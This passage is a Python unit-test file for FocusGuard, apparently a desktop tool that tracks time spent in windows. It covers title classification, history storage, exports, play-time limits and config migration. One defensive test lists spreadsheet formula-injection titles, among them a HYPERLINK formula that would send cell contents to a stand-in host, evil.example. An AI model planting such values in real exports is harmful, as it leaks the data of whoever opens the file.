"""Unit tests for FocusGuard core logic, storage, rules, and exports."""

from __future__ import annotations

import csv
import contextlib
import datetime as dt
import importlib.util
import json
import sqlite3
import os
import re
import subprocess
import sys
import tempfile
import time
import tracemalloc
import unittest
from pathlib import Path
from unittest import mock

PLUGIN_DIR = Path(__file__).resolve().parent.parent
BIN_DIR = PLUGIN_DIR / "bin"
if str(BIN_DIR) not in sys.path:
    sys.path.insert(0, str(BIN_DIR))

import focusguard_apps  # noqa: E402
import focusguard_sound  # noqa: E402
from focusguard_coach import Coach, clean_settings  # noqa: E402
import focusguard_core  # noqa: E402
from focusguard_core import (  # noqa: E402
    PRIVATE_WINDOW_TITLE,
    ACTIVITIES,
    ACTIVITY_LABELS,
    ACTIVITY_SURE,
    CONFIG_SCHEMA,
    DEFAULT_ACTIVITY,
    ActivityStore,
    Classifier,
    activity_in_name,
    LimitEvaluator,
    PlayBank,
    clean_limit_repeat,
    clean_warnings,
    ensure_config,
    good_limits,
    is_in_schedule,
    is_private_window,
    load_default_config,
    normalize_activity,
    normalize_group,
    objects_in,
    redact_title_if_private,
    rule_matches,
    save_config,
)
import focusguard_ml  # noqa: E402
from focusguard_ml import PersonalClassifier, extract_features  # noqa: E402


# The apps installed here must not change what the tests see.
os.environ["XDG_DATA_HOME"] = os.environ["XDG_DATA_DIRS"] = "/nonexistent"

# Tests must never make a sound: no player can be found.
focusguard_sound.shutil = mock.Mock(which=lambda _name: None)


def _enforcing(path) -> None:
    """A config whose limits may close windows. A new installation only reminds."""
    save_config({**load_default_config(PLUGIN_DIR / "default-config.json"), "enforcementMode": "enforce"}, Path(path))


def _load_daemon_module():
    spec = importlib.util.spec_from_file_location(
        "focusguard_daemon", BIN_DIR / "focusguard-daemon.py"
    )
    assert spec is not None and spec.loader is not None
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def _load_dashboard_module():
    spec = importlib.util.spec_from_file_location(
        "focusguard_dashboard", BIN_DIR / "focusguard-dashboard.py"
    )
    assert spec is not None and spec.loader is not None
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


class TestClassifier(unittest.TestCase):
    def setUp(self) -> None:
        self.cfg = load_default_config(PLUGIN_DIR / "default-config.json")
        self.clf = Classifier(self.cfg["categories"], self.cfg.get("studyKeywords", []))

    def test_youtube_lecture_and_exam_beats_video_and_gaming(self) -> None:
        cat, grp = self.clf.classify("firefox", "MIT 6.006 Lecture 1 - YouTube")
        self.assertEqual(cat, "Focus > Study & Research")
        self.assertEqual(grp, "work")

        cat2, grp2 = self.clf.classify("chromium", "Python Tutorial for Beginners - YouTube")
        self.assertEqual(cat2, "Focus > Study & Research")
        self.assertEqual(grp2, "work")

        cat3, grp3 = self.clf.classify("brave-browser", "Calculus 2 Final Exam Revision - YouTube")
        self.assertEqual(cat3, "Focus > Study & Research")
        self.assertEqual(grp3, "work")

        cat4, grp4 = self.clf.classify("brave-browser", "3Blue1Brown Essence of Linear Algebra - YouTube")
        self.assertEqual(cat4, "Focus > Study & Research")
        self.assertEqual(grp4, "work")

    def test_youtube_gaming_and_video(self) -> None:
        cat_game, grp_game = self.clf.classify("firefox", "Minecraft Hardcore Episode 12 - YouTube")
        self.assertEqual(cat_game, "Chill > Gaming")
        self.assertEqual(grp_game, "play")

        cat_vid, grp_vid = self.clf.classify("firefox", "Funny Cats Compilation - YouTube")
        self.assertEqual(cat_vid, "Chill > Video")
        self.assertEqual(grp_vid, "play")

    def test_coding_notes_social_communication_and_fallback(self) -> None:
        self.assertEqual(self.clf.classify("kitty", "bash"), ("Focus > Coding", "work"))
        self.assertEqual(self.clf.classify("obsidian", "Vault"), ("Focus > Notes & Reading", "work"))
        self.assertEqual(self.clf.classify("firefox", "r/linux - Reddit"), ("Chill > Social", "play"))
        self.assertEqual(self.clf.classify("discord", "General"), ("Communication", "neutral"))
        self.assertEqual(self.clf.classify("mystery-app", "Untitled"), ("Uncategorized", "neutral"))

    def test_override_group_and_productivity_alias(self) -> None:
        self.assertEqual(normalize_group("productivity"), "work")
        self.assertEqual(normalize_group("PRODUCTIVITY"), "work")
        self.assertEqual(normalize_group("work"), "work")
        self.assertIsNone(normalize_group("unknown"))

        cat, grp = self.clf.classify("firefox", "Funny Cats - YouTube", override_group="work")
        self.assertEqual(cat, "Chill > Video")
        self.assertEqual(grp, "work")

        cat2, grp2 = self.clf.classify("firefox", "Funny Cats - YouTube", override_group="productivity")
        self.assertEqual(cat2, "Chill > Video")
        self.assertEqual(grp2, "work")

    def test_study_keywords_highest_priority(self) -> None:
        clf = Classifier(
            self.cfg["categories"],
            study_keywords=["CS301", "مراجعة", "  "],
        )
        # Beats Chill > Video on YouTube
        cat, grp = clf.classify("brave-browser", "CS301 Week 4 Walkthrough - YouTube")
        self.assertEqual(cat, "Focus > Study & Research")
        self.assertEqual(grp, "work")

        # Case-insensitive & non-English substring
        cat2, grp2 = clf.classify("brave-browser", "مراجعة الفصل الأول - YouTube")
        self.assertEqual(cat2, "Focus > Study & Research")
        self.assertEqual(grp2, "work")

        # Even beats Chill > Gaming regex when keyword matches
        cat3, grp3 = clf.classify("brave-browser", "cs301 Minecraft Agent Demo - YouTube")
        self.assertEqual(cat3, "Focus > Study & Research")
        self.assertEqual(grp3, "work")


class TestActivityStore(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = tempfile.TemporaryDirectory()
        self.db_path = Path(self.tmp.name) / "activity.db"
        self.store = ActivityStore(self.db_path)

    def tearDown(self) -> None:
        self.store.close()
        self.tmp.cleanup()

    def test_span_recording_noise_filter_and_merging(self) -> None:
        base = 1_700_000_000.0
        # < 0.5s ignored
        self.assertFalse(
            self.store.record_span(base, base + 0.3, "kitty", "vim", "Work > Coding", "work", False)
        )
        # First valid span: 10s
        self.assertTrue(
            self.store.record_span(base, base + 10.0, "kitty", "vim", "Work > Coding", "work", False)
        )
        # Adjacent identical span within 2s gap -> merged into single row
        self.assertTrue(
            self.store.record_span(base + 11.5, base + 25.0, "kitty", "vim", "Work > Coding", "work", False)
        )
        row_count = self.store._conn.execute("SELECT COUNT(*) FROM spans").fetchone()[0]
        self.assertEqual(row_count, 1)

        # Gap > 2s -> separate row
        self.assertTrue(
            self.store.record_span(base + 30.0, base + 40.0, "kitty", "vim", "Work > Coding", "work", False)
        )
        row_count = self.store._conn.execute("SELECT COUNT(*) FROM spans").fetchone()[0]
        self.assertEqual(row_count, 2)

        summary = self.store.query_summary(base, base + 50.0)
        self.assertEqual(summary["workSec"], 35)
        self.assertEqual(summary["playSec"], 0)

    def test_only_the_user_can_read_the_history(self) -> None:
        """It holds window titles: also when an earlier version, or a sync tool, left it open to others."""
        self.store.record_span(0.0, 60.0, "brave", "My bank", "Uncategorized", "neutral", False)
        files = [Path(f"{self.db_path}{end}") for end in ("", "-wal", "-shm")]
        self.assertEqual([p.stat().st_mode & 0o777 for p in files], [0o600] * 3)
        for path in files:
            path.chmod(0o644)
        ActivityStore(self.db_path).close()
        self.assertEqual([p.stat().st_mode & 0o777 for p in files], [0o600] * 3)
        saved = [self.store.export_aw_json(0, 60, self.db_path.with_name("new") / "o.json"), self.store.export_csv(0, 60, self.db_path.with_name("o.csv"))]
        self.assertEqual([p.stat().st_mode & 0o777 for p in saved], [0o600] * 2)

    def test_a_new_history_is_private_before_anything_is_in_it(self) -> None:
        seen, connect = [], sqlite3.connect
        with mock.patch.object(focusguard_core.sqlite3, "connect", side_effect=lambda path: seen.append(os.stat(path).st_mode & 0o777) or connect(path)):
            ActivityStore(Path(self.tmp.name) / "new.db").close()
        self.assertEqual(seen, [0o600])

    def test_the_data_folder_is_the_users_alone(self) -> None:
        folder = Path(self.tmp.name) / "share" / "focusguard"
        folder.mkdir(parents=True)
        folder.chmod(0o755)
        with mock.patch.object(focusguard_core, "DB_PATH", folder / "activity.db"):
            ActivityStore().close()
            self.assertEqual(folder.stat().st_mode & 0o777, 0o700)
        Path(self.tmp.name).chmod(0o755)
        ActivityStore(Path(self.tmp.name) / "other.db").close()
        self.assertEqual(Path(self.tmp.name).stat().st_mode & 0o777, 0o755, "a folder named by the caller is not ours")

    def test_a_title_is_never_a_formula_in_the_csv(self) -> None:
        """A page chooses its title, and a spreadsheet runs a cell that begins like this."""
        titles = ('=HYPERLINK("http://evil.example/"&A1)', "+1", "-1", "@SUM(A1)", "\t=1", "\r=1", "Plain = title")
        for i, title in enumerate(titles):
            self.store.record_span(i * 60.0, i * 60.0 + 50, "brave", title, "Uncategorized", "neutral", False)
        with self.store.export_csv(0, 9000, Path(self.tmp.name) / "o.csv").open(encoding="utf-8", newline="") as fh:
            self.assertEqual([row["title"] for row in csv.DictReader(fh)], ["'" + t for t in titles[:-1]] + [titles[-1]])

    def fill(self, count: int) -> None:
        self.store.conn.executemany(
            "INSERT INTO spans (start_ts, end_ts, app, title, category, group_name, is_afk) VALUES (?, ?, 'code', ?, 'Work > Coding', 'work', ?)",
            ((i * 10.0, i * 10.0 + 9, f"File {i} " + "x" * 200, i % 5 == 0) for i in range(count)),
        )
        self.store.conn.commit()

    def test_a_json_export_looks_like_json_dump_wrote_it(self) -> None:
        """It is written piece by piece, and holds odd titles and empty lists too."""
        out = Path(self.tmp.name) / "o.json"
        odd = ('"events": []', "two\nlines \\n", "قرآن \u2028 😀", "")
        for count in range(len(odd) + 1):
            for afk in (True, False):
                with self.subTest(count=count, afk=afk):
                    self.store.clear_history()
                    for i, title in enumerate(odd[:count]):
                        self.store.record_span(i * 60.0, i * 60.0 + 50, f"app{i}", title, "Uncategorized", "neutral", afk and i % 2 == 0)
                    text = self.store.export_aw_json(0, 9000, out).read_text(encoding="utf-8")
                    data = json.loads(text)
                    self.assertEqual(text, json.dumps(data, indent=2, ensure_ascii=False) + "\n")
                    windows, presence = (b["events"] for b in data["buckets"].values())
                    self.assertEqual(len(presence), count)
                    self.assertEqual([e["data"]["title"] for e in windows], [t for i, t in enumerate(odd[:count]) if not (afk and i % 2 == 0)])

    def test_an_export_never_holds_the_history_in_memory(self) -> None:
        self.fill(20000)
        out = Path(self.tmp.name) / "o"
        for export in (self.store.export_csv, self.store.export_aw_json):
            with self.subTest(export.__name__):
                tracemalloc.start()
                try:
                    export(0, 1e9, out)
                    peak = tracemalloc.get_traced_memory()[1]
                finally:
                    tracemalloc.stop()
                self.assertGreater(out.stat().st_size, 5_000_000)
                self.assertLess(peak, 500_000)

    def test_an_export_has_a_largest_size(self) -> None:
        self.fill(200)
        out = Path(self.tmp.name) / "o"
        for export in (self.store.export_csv, self.store.export_aw_json):
            with self.subTest(export.__name__):
                size = export(0, 1e9, out).stat().st_size
                with mock.patch.object(focusguard_core, "MAX_EXPORT_BYTES", size):
                    self.assertEqual(export(0, 1e9, out).stat().st_size, size)
                with mock.patch.object(focusguard_core, "MAX_EXPORT_BYTES", size - 1):
                    with self.assertRaisesRegex(ValueError, "Choose a shorter time"):
                        export(0, 1e9, out)
                self.assertEqual(out.stat().st_size, size, "the earlier export stays")
                self.assertEqual([p for p in out.parent.iterdir() if p.name.startswith(".focusguard-")], [])
                self.assertFalse(self.store.conn.in_transaction)

    def test_an_export_is_private_and_goes_where_it_is_told(self) -> None:
        self.fill(3)
        here = Path(self.tmp.name)
        (here / "open.csv").write_text("before")
        (here / "open.csv").chmod(0o644)
        (here / "link.csv").symlink_to(here / "open.csv")
        self.assertEqual(self.store.export_csv(0, 9000, here / "link.csv"), here / "link.csv")
        self.assertTrue((here / "link.csv").is_symlink())
        self.assertEqual((here / "open.csv").stat().st_mode & 0o777, 0o600)
        self.assertEqual(len((here / "open.csv").read_text().splitlines()), 4)
        os.mkfifo(here / "pipe")
        reader = subprocess.Popen(["cat", here / "pipe"], stdout=subprocess.PIPE)
        self.store.export_csv(0, 9000, here / "pipe")
        self.assertEqual(reader.communicate(timeout=5)[0], (here / "open.csv").read_bytes())

    def test_deleted_titles_are_gone_from_the_files(self) -> None:
        now = time.time()
        for scope in ("today", "all"):
            with self.subTest(scope):
                for i in range(200):
                    self.store.record_span(now - 1 - i / 1000, now - i / 1000, "brave", f"Secret {i} " + "y" * 300, "Uncategorized", "neutral", False)
                self.store.clear_history(scope)
                for end in ("", "-wal"):
                    self.assertNotIn(b"Secret", Path(f"{self.db_path}{end}").read_bytes())

    def test_a_title_cannot_be_endless(self) -> None:
        for space in (" ", "\u00a0", "\t"):
            title = "Video" + space * 200_000 + "- YouTube"
            kept, private = focusguard_core.redact_title_if_private("brave", title, None)
            self.assertEqual((len(kept), private), (focusguard_core.MAX_TITLE, False))
            began = time.perf_counter()
            self.assertIn("video", focusguard_ml.clean_title(title).lower())
            focusguard_ml.PersonalClassifier(self.store.conn).judge("brave", title)
            self.assertLess(time.perf_counter() - began, 2, "stored titles may be longer")

    def test_both_lists_of_a_json_export_are_from_the_same_moment(self) -> None:
        self.fill(3)
        out, dumps, other = Path(self.tmp.name) / "o.json", json.dumps, ActivityStore(self.db_path)
        self.addCleanup(other.close)

        def store_meanwhile(event, **how):
            if "timestamp" in event:
                other.record_span(500.0, 560.0, "brave", "Later", "Uncategorized", "neutral", False)
            return dumps(event, **how)

        with mock.patch.object(focusguard_core.json, "dumps", side_effect=store_meanwhile):
            self.store.export_aw_json(0, 9000, out)
        windows, presence = (b["events"] for b in json.loads(out.read_text())["buckets"].values())
        self.assertEqual((len(windows), len(presence)), (2, 3))

    def test_queries_and_exports(self) -> None:
        day_start = dt.datetime(2026, 5, 10, 9, 0, 0).timestamp()
        self.store.record_span(day_start, day_start + 1800, "code", "main.py", "Work > Coding", "work", False)
        self.store.record_span(day_start + 1800, day_start + 2400, "steam", "Steam", "Chill > Gaming", "play", False)
        self.store.record_span(day_start + 2400, day_start + 2700, "steam", "Steam", "Chill > Gaming", "play", True)

        summary = self.store.query_summary(day_start, day_start + 3600)
        self.assertEqual(summary["workSec"], 1800)
        self.assertEqual(summary["playSec"], 600)
        self.assertEqual(summary["afkSec"], 300)

        cats = self.store.query_categories(day_start, day_start + 3600)
        self.assertEqual(cats[0]["name"], "Work > Coding")
        self.assertEqual(cats[0]["seconds"], 1800)

        apps = self.store.query_top_apps(day_start, day_start + 3600)
        self.assertEqual(apps[0]["app"], "code")

        titles = self.store.query_top_titles(day_start, day_start + 3600)
        self.assertEqual(titles[0]["title"], "main.py")

        hourly = self.store.query_hourly(day_start, day_start + 3600)
        self.assertEqual(len(hourly), 24)
        self.assertEqual(hourly[9]["workSec"], 1800)
        self.assertEqual(hourly[9]["playSec"], 600)

        # ActivityWatch JSON export
        aw_path = Path(self.tmp.name) / "export.json"
        self.store.export_aw_json(day_start, day_start + 3600, aw_path)
        aw_data = json.loads(aw_path.read_text(encoding="utf-8"))
        self.assertIn("buckets", aw_data)
        bucket_keys = list(aw_data["buckets"].keys())
        self.assertTrue(any(k.startswith("aw-watcher-window_") for k in bucket_keys))
        self.assertTrue(any(k.startswith("aw-watcher-afk_") for k in bucket_keys))
        win_bucket = next(v for k, v in aw_data["buckets"].items() if k.startswith("aw-watcher-window_"))
        afk_bucket = next(v for k, v in aw_data["buckets"].items() if k.startswith("aw-watcher-afk_"))
        self.assertEqual(len(win_bucket["events"]), 2)
        self.assertEqual(len(afk_bucket["events"]), 3)

        # CSV export
        csv_path = Path(self.tmp.name) / "export.csv"
        self.store.export_csv(day_start, day_start + 3600, csv_path)
        with csv_path.open("r", encoding="utf-8") as fh:
            rows = list(csv.DictReader(fh))
        self.assertEqual(len(rows), 3)
        self.assertEqual(rows[0]["app"], "code")
        self.assertEqual(rows[2]["is_afk"], "True")


class TestPlayBank(unittest.TestCase):
    def test_ratio_mode_and_cap(self) -> None:
        cfg = {
            "playBank": {
                "enabled": True,
                "mode": "ratio",
                "earnMinutesPerWorkHour": 20,
                "dailyBasePlayMinutes": 15,
                "dailyMaxPlayMinutes": 120,
                "fixedDailyPlayMinutes": 60,
            }
        }
        # 3h work -> 15m base + 60m earned = 75m (4500s)
        res = PlayBank.compute(work_sec=3 * 3600, play_sec=1000, config=cfg)
        self.assertAlmostEqual(res["earned_sec"], 4500.0)
        self.assertAlmostEqual(res["remaining_sec"], 3500.0)

        # 10h work -> capped at 120m (7200s)
        capped = PlayBank.compute(work_sec=10 * 3600, play_sec=0, config=cfg)
        self.assertAlmostEqual(capped["earned_sec"], 7200.0)

    def test_fixed_mode(self) -> None:
        cfg = {
            "playBank": {
                "enabled": True,
                "mode": "fixed",
                "fixedDailyPlayMinutes": 45,
                "dailyMaxPlayMinutes": 120,
            }
        }
        res = PlayBank.compute(work_sec=0, play_sec=600, config=cfg)
        self.assertAlmostEqual(res["earned_sec"], 2700.0)
        self.assertAlmostEqual(res["remaining_sec"], 2100.0)


class TestSchedules(unittest.TestCase):
    def test_daytime_schedule(self) -> None:
        sched = {"days": [1, 2, 3, 4, 5], "start": "09:00", "end": "17:00"}
        # Monday 10:30
        self.assertTrue(is_in_schedule(sched, dt.datetime(2026, 5, 11, 10, 30)))
        # Monday 18:00
        self.assertFalse(is_in_schedule(sched, dt.datetime(2026, 5, 11, 18, 0)))
        # Saturday 10:30
        self.assertFalse(is_in_schedule(sched, dt.datetime(2026, 5, 16, 10, 30)))

    def test_overnight_schedule(self) -> None:
        # Friday night 22:00 through Saturday 06:00
        sched = {"days": [5], "start": "22:00", "end": "06:00"}
        # Friday 23:00 -> active
        self.assertTrue(is_in_schedule(sched, dt.datetime(2026, 5, 15, 23, 0)))
        # Saturday 02:30 -> active (belongs to Friday's overnight window)
        self.assertTrue(is_in_schedule(sched, dt.datetime(2026, 5, 16, 2, 30)))
        # Saturday 06:00 -> inactive
        self.assertFalse(is_in_schedule(sched, dt.datetime(2026, 5, 16, 6, 0)))
        # Friday 02:30 -> inactive (Thursday not in days)
        self.assertFalse(is_in_schedule(sched, dt.datetime(2026, 5, 15, 2, 30)))


class TestLimitEvaluator(unittest.TestCase):
    def setUp(self) -> None:
        self.now = dt.datetime(2026, 5, 11, 14, 0, 0)  # Monday 14:00
        self.gaming_timer = {
            "id": "gaming-timer",
            "name": "Gaming Limit",
            "enabled": True,
            "matchType": "category",
            "pattern": "^Chill > Gaming$",
            "mode": "timer",
            "dailyMinutes": 45,
            "usePlayBank": True,
            "schedule": None,
            "action": "close",
        }
        self.video_remind = {
            "id": "video-remind",
            "name": "Video Reminder",
            "enabled": True,
            "matchType": "category",
            "pattern": "^Chill > Video$",
            "mode": "remind",
            "dailyMinutes": 30,
            "usePlayBank": False,
            "schedule": None,
            "action": "close",
        }
        self.gaming_block = {
            "id": "gaming-block",
            "name": "Study Block",
            "enabled": True,
            "matchType": "category",
            "pattern": "^Chill > Gaming$",
            "mode": "block",
            "dailyMinutes": 0,
            "usePlayBank": False,
            "schedule": {"days": [1, 2, 3, 4, 5], "start": "09:00", "end": "17:00"},
            "action": "close",
        }

    def test_next_wakeup_thresholds(self) -> None:
        # 45m limit, 35m used -> 10m (600s) remaining; warnings [5, 1] -> next wakeup in 300s (at 5m mark)
        dec = LimitEvaluator.evaluate(
            rules=[self.gaming_timer],
            app="steam",
            title="Steam",
            category="Chill > Gaming",
            group_name="play",
            now_dt=self.now,
            rule_used_sec={"gaming-timer": 35 * 60},
            play_bank_remaining_sec=3600,
            enforcement_mode="enforce",
            warnings_minutes=[5, 1],
        )
        self.assertEqual(dec["status"], "ok")
        self.assertAlmostEqual(dec["remaining_sec"], 600.0)
        self.assertAlmostEqual(dec["next_wakeup_sec"], 300.0)

        # 4m (240s) remaining -> warn, next wakeup in 180s (at 1m mark)
        dec2 = LimitEvaluator.evaluate(
            rules=[self.gaming_timer],
            app="steam",
            title="Steam",
            category="Chill > Gaming",
            group_name="play",
            now_dt=self.now,
            rule_used_sec={"gaming-timer": 41 * 60},
            play_bank_remaining_sec=3600,
            enforcement_mode="enforce",
            warnings_minutes=[5, 1],
        )
        self.assertEqual(dec2["status"], "warn")
        self.assertTrue(dec2["should_notify"])
        self.assertFalse(dec2["should_close"])
        self.assertAlmostEqual(dec2["next_wakeup_sec"], 180.0)

        # 45s remaining -> warn, next wakeup in 45s (at expiry)
        dec3 = LimitEvaluator.evaluate(
            rules=[self.gaming_timer],
            app="steam",
            title="Steam",
            category="Chill > Gaming",
            group_name="play",
            now_dt=self.now,
            rule_used_sec={"gaming-timer": 45 * 60 - 45},
            play_bank_remaining_sec=3600,
            enforcement_mode="enforce",
            warnings_minutes=[5, 1],
        )
        self.assertEqual(dec3["status"], "warn")
        self.assertAlmostEqual(dec3["next_wakeup_sec"], 45.0)

    def test_timer_enforce_vs_global_remind_vs_snooze(self) -> None:
        # Exceeded in enforce mode -> should_close True
        dec = LimitEvaluator.evaluate(
            rules=[self.gaming_timer],
            app="steam",
            title="Steam",
            category="Chill > Gaming",
            group_name="play",
            now_dt=self.now,
            rule_used_sec={"gaming-timer": 50 * 60},
            play_bank_remaining_sec=3600,
            enforcement_mode="enforce",
        )
        self.assertEqual(dec["status"], "exceeded")
        self.assertTrue(dec["should_close"])

        # Global remind override -> should_close False
        dec_rem = LimitEvaluator.evaluate(
            rules=[self.gaming_timer],
            app="steam",
            title="Steam",
            category="Chill > Gaming",
            group_name="play",
            now_dt=self.now,
            rule_used_sec={"gaming-timer": 50 * 60},
            play_bank_remaining_sec=3600,
            enforcement_mode="remind",
        )
        self.assertEqual(dec_rem["status"], "exceeded")
        self.assertFalse(dec_rem["should_close"])
        self.assertTrue(dec_rem["should_notify"])

        # Snoozed for 5m -> status ok, should_close False, wakeup in 300s
        dec_snooze = LimitEvaluator.evaluate(
            rules=[self.gaming_timer],
            app="steam",
            title="Steam",
            category="Chill > Gaming",
            group_name="play",
            now_dt=self.now,
            rule_used_sec={"gaming-timer": 50 * 60},
            play_bank_remaining_sec=3600,
            enforcement_mode="enforce",
            snoozed_until_map={"gaming-timer": self.now.timestamp() + 300},
        )
        self.assertEqual(dec_snooze["status"], "ok")
        self.assertFalse(dec_snooze["should_close"])
        self.assertAlmostEqual(dec_snooze["next_wakeup_sec"], 300.0)

    def test_remind_mode_never_closes_and_block_closes(self) -> None:
        dec_vid = LimitEvaluator.evaluate(
            rules=[self.video_remind],
            app="firefox",
            title="Cats - YouTube",
            category="Chill > Video",
            group_name="play",
            now_dt=self.now,
            rule_used_sec={"video-remind": 40 * 60},
            play_bank_remaining_sec=0,
            enforcement_mode="enforce",
        )
        self.assertEqual(dec_vid["status"], "exceeded")
        self.assertFalse(dec_vid["should_close"])
        self.assertTrue(dec_vid["should_notify"])

        dec_blk = LimitEvaluator.evaluate(
            rules=[self.gaming_block],
            app="steam",
            title="Steam",
            category="Chill > Gaming",
            group_name="play",
            now_dt=self.now,
            rule_used_sec={},
            play_bank_remaining_sec=3600,
            enforcement_mode="enforce",
        )
        self.assertEqual(dec_blk["status"], "blocked")
        self.assertTrue(dec_blk["should_close"])


class TestConfigBootstrap(unittest.TestCase):
    def test_ensure_config_copies_default(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            cfg_path = Path(tmp) / "focusguard" / "config.json"
            cfg = ensure_config(cfg_path, PLUGIN_DIR / "default-config.json")
            self.assertTrue(cfg_path.exists())
            self.assertEqual(cfg["schemaVersion"], CONFIG_SCHEMA)
            self.assertEqual(cfg["minDwellSeconds"], 3)
            self.assertEqual(cfg["enforcementMode"], "remind", "no window is closed before the user asks for it")
            self.assertEqual(cfg["studyKeywords"], [])


class TestLegacyCategoryRename(unittest.TestCase):
    def test_an_update_keeps_a_change_saved_meanwhile(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "config.json"
            path.write_text(json.dumps({"schemaVersion": 1, "snoozeMinutes": 5}))
            real = focusguard_core.config_lock

            def after_someone_else(where):
                path.write_text(json.dumps({"schemaVersion": 1, "snoozeMinutes": 9}))
                return real(where)

            with mock.patch.object(focusguard_core, "config_lock", after_someone_else):
                self.assertEqual(ensure_config(path)["snoozeMinutes"], 9)
            self.assertEqual(json.loads(path.read_text())["snoozeMinutes"], 9)

    def test_an_update_works_while_the_same_thread_holds_the_lock(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "config.json"
            path.write_text(json.dumps({"schemaVersion": 1}))
            with focusguard_core.config_lock(path):
                self.assertGreater(ensure_config(path)["schemaVersion"], 1)

    def test_odd_away_settings_are_corrected(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "config.json"
            for raw, want in ((None, 180), ("soon", 180), (True, 180), (0, 180), (5, 10), (240, 240), (float("inf"), 3600)):
                path.write_text(json.dumps({"schemaVersion": 1, "afkTimeoutSeconds": raw, "presence": {"maxWatchMinutes": 0.5}}))
                config = ensure_config(path)
                self.assertEqual((config["afkTimeoutSeconds"], config["presence"]["maxWatchMinutes"]), (want, 1))

    def test_config_rules_and_history_are_renamed(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            cfg_path = Path(tmp) / "config.json"
            old = {
                "categories": [{"name": "Productivity > Coding"}, {"name": "Play > Gaming"}, {"name": "Playlists"}],
                "limits": [
                    {"id": "a", "matchType": "category", "pattern": "^Play > Gaming$"},
                    {"id": "b", "matchType": "title", "pattern": "Play > Me"},
                    {"id": "c", "matchType": "category", "pattern": "^(Play > Video|Play > Social)$"},
                    {"id": "d", "matchType": "category", "pattern": r"(?i)\bplay\s*>|^(Play|Productivity) > |Playlists"},
                ],
            }
            cfg_path.write_text(json.dumps(old), encoding="utf-8")
            ensure_config(cfg_path, PLUGIN_DIR / "default-config.json")
            saved = json.loads(cfg_path.read_text(encoding="utf-8"))
            self.assertEqual([c["name"] for c in saved["categories"]], ["Focus > Coding", "Chill > Gaming", "Playlists"])
            self.assertEqual(
                [r["pattern"] for r in saved["limits"]],
                ["^Chill > Gaming$", "Play > Me", "^((?:Chill|Play) > Video|(?:Chill|Play) > Social)$",
                 r"(?i)\b(?:Chill|Play)\s*>|^((?:Chill|Play)|(?:Focus|Productivity)) > |Playlists"],
            )

            # Later loads leave rules alone, whatever the user calls a category.
            saved["categories"].append({"name": "Role Play > Board"})
            saved["limits"].append({"id": "e", "matchType": "category", "pattern": "^Role Play > Board$"})
            cfg_path.write_text(json.dumps(saved), encoding="utf-8")
            again = ensure_config(cfg_path, PLUGIN_DIR / "default-config.json")
            self.assertEqual(again["limits"], saved["limits"])

            db_path = Path(tmp) / "activity.db"
            with ActivityStore(db_path) as store:
                store.record_span(1000, 1100, "steam", "Steam", "Play > Gaming", "play", False)
                store.record_span(2000, 2100, "code", "a.py", "Productivity > Coding", "work", False)
                store.conn.execute("PRAGMA user_version = 0;")
                store.conn.commit()
            with ActivityStore(db_path) as store:
                names = [r[0] for r in store.conn.execute("SELECT category FROM spans ORDER BY start_ts")]
            self.assertEqual(names, ["Chill > Gaming", "Focus > Coding"])


class TestDaemonAppOverride(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = tempfile.TemporaryDirectory()
        self.cfg_path = Path(self.tmp.name) / "config.json"
        self.db_path = Path(self.tmp.name) / "activity.db"
        self.daemon_mod = _load_daemon_module()
        _enforcing(self.cfg_path)
        self.daemon = self.daemon_mod.FocusGuardDaemon(
            config_path=self.cfg_path,
            db_path=self.db_path,
        )
        self.daemon.config["minDwellSeconds"] = 0

    def tearDown(self) -> None:
        self.daemon.selector.close()
        self.daemon.store.close()
        self.tmp.cleanup()

    def test_app_override_persists_across_tabs_alttab_expires_and_clears(self) -> None:
        emitted = []
        with mock.patch.object(self.daemon_mod, "_emit", side_effect=emitted.append):
            # Start on Brave watching YouTube (normally Chill > Video)
            self.daemon._handle_hypr_line("activewindowv2>>abc1")
            self.daemon._handle_hypr_line("activewindow>>brave-browser,Funny Cats - YouTube")
            self.assertEqual(self.daemon.active_category, "Chill > Video")
            self.assertEqual(self.daemon.active_group, "play")

            # Start a 60m Study Session via app_override with "productivity" alias
            self.daemon._handle_command(
                {"cmd": "app_override", "app": "brave-browser", "group": "productivity", "minutes": 60}
            )
            self.assertEqual(self.daemon.active_category, "Focus > Study Session")
            self.assertEqual(self.daemon.active_group, "work")
            status_msg = [m for m in emitted if m.get("event") == "status"][-1]
            self.assertEqual(status_msg["active"]["appOverride"]["group"], "work")
            self.assertGreater(status_msg["active"]["appOverride"]["remainingSec"], 3500)

            # Switch YouTube tab title inside Brave -> stays Study Session
            self.daemon._handle_hypr_line("windowtitlev2>>abc1,Random Vlog - YouTube")
            self.assertEqual(self.daemon.active_category, "Focus > Study Session")
            self.assertEqual(self.daemon.active_group, "work")

            # Alt-Tab away to kitty -> kitty is classified normally (no appOverride)
            self.daemon._handle_hypr_line("activewindowv2>>def2")
            self.daemon._handle_hypr_line("activewindow>>kitty,bash")
            self.assertEqual(self.daemon.active_category, "Focus > Coding")
            self.assertEqual(self.daemon.active_group, "work")

            # Alt-Tab back to Brave -> still Study Session!
            self.daemon._handle_hypr_line("activewindowv2>>abc1")
            self.daemon._handle_hypr_line("activewindow>>brave-browser,Another Video - YouTube")
            self.assertEqual(self.daemon.active_category, "Focus > Study Session")
            self.assertEqual(self.daemon.active_group, "work")

            # _evaluate_limits schedules wakeup for app_override expiry
            now = time.time()
            self.daemon.app_overrides["brave-browser"] = ("work", now + 12.0)
            wakeup = self.daemon._evaluate_limits(now)
            self.assertIsNotNone(wakeup)
            self.assertAlmostEqual(wakeup, 12.0, delta=0.5)

            # Once expired, _evaluate_limits reverts Brave back to Chill > Video
            self.daemon._evaluate_limits(now + 15.0)
            self.assertNotIn("brave-browser", self.daemon.app_overrides)
            self.assertEqual(self.daemon.active_category, "Chill > Video")
            self.assertEqual(self.daemon.active_group, "play")
            self.daemon._emit_status(now + 15.0)
            status_after_exp = [m for m in emitted if m.get("event") == "status"][-1]
            self.assertEqual(status_after_exp["active"]["appOverride"], {"group": None, "remainingSec": 0})

            # Set again and clear explicitly with "auto"
